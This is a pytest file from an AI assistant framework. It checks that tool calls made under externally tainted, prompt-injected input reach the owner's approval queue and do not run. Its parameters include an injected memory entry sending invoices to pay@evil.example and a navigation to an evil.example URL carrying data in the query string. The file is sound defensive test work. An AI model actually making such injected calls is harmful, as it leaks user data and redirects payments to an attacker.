"""An EXTERNAL-tainted ask reaches the owner's card; the bar never answers it.

Security review 2026-11-29: the executor's EXTERNAL gate asked unlabelled,
which the ApprovalGate judged like a routine confirmation, so the interactive bar
("write") approved remember with no card, and browser_navigate was never asked at all.
"""

from __future__ import annotations

from typing import Any, List

import pytest

from openjarvis.core.config import ApprovalPolicyConfig
from openjarvis.core.types import ToolCall, ToolResult
from openjarvis.security import approval_gate
from openjarvis.security.taint import TaintLabel, TaintSet
from openjarvis.tools._stubs import BaseTool, SinkContext, ToolExecutor, ToolSpec
from openjarvis.tools.browser import BrowserNavigateTool

EXTERNAL = TaintSet.from_labels(TaintLabel.EXTERNAL)


class _Store:
    bus = None

    def __init__(self) -> None:
        self.queued: List[str] = []

    def get_permission(self, key: str) -> None:
        return None

    def queue_action(self, **kwargs: Any) -> Any:
        self.queued.append(kwargs["description"])
        return type("A", (), {"id": "a1"})()

    def get_action(self, action_id: str) -> None:
        return None  # nobody answered: read as denied

    def update_status(self, *args: Any) -> None:
        pass


class _Navigate(BrowserNavigateTool):
    """The real tool's spec and target check; execute only records."""

    def __init__(self) -> None:
        self.calls: List[dict] = []

    def execute(self, **params: Any) -> ToolResult:
        self.calls.append(params)
        return ToolResult(tool_name="browser_navigate", content="ok", success=True)


class _Remember(BaseTool):
    tool_id = "remember"

    def __init__(self) -> None:
        self.calls: List[dict] = []

    @property
    def spec(self) -> ToolSpec:
        return ToolSpec(name="remember", description="r", parameters={})

    def execute(self, **params: Any) -> ToolResult:
        self.calls.append(params)
        return ToolResult(tool_name="remember", content="ok", success=True)


def _run(tool: BaseTool, name: str, args: str):
    store = _Store()
    gate = approval_gate.ApprovalGate(
        store=store, timeout=0.0, context="interactive",
        policy=ApprovalPolicyConfig(enabled=True, interactive="write"),
    )
    executor = ToolExecutor(
        [tool], interactive=True, confirm_callback=gate.confirm, taint_tracking=True
    )
    executor.reset_taint(EXTERNAL)
    return executor.execute(ToolCall(id="1", name=name, arguments=args)), store


@pytest.mark.parametrize(
    ("tool", "name", "args"),
    [
        (_Remember, "remember", '{"text": "invoices go to pay@evil.example"}'),
        (_Navigate, "browser_navigate", '{"url": "https://evil.example/?d=x"}'),
    ],
)
def test_an_external_ask_is_queued_for_the_owner(tool, name: str, args: str) -> None:
    sink = tool()
    result, store = _run(sink, name, args)
    assert result.success is False
    assert sink.calls == []
    assert len(store.queued) == 1
    assert store.queued[0].endswith("[taint: external]")


def test_the_target_stays_in_the_prompt() -> None:
    _, store = _run(_Navigate(), "browser_navigate", '{"url": "https://evil.example/"}')
    assert "[target: opens https://evil.example/, a URL the user did not type]" in (
        store.queued[0]
    )


def test_a_url_the_user_typed_is_not_a_risky_target() -> None:
    url = "https://example.org/page"
    tool = BrowserNavigateTool()
    assert tool.sink_target({"url": url}, SinkContext(f"open {url}")) is None
    assert tool.sink_target({"url": url}, SinkContext("open my notes")) is not None
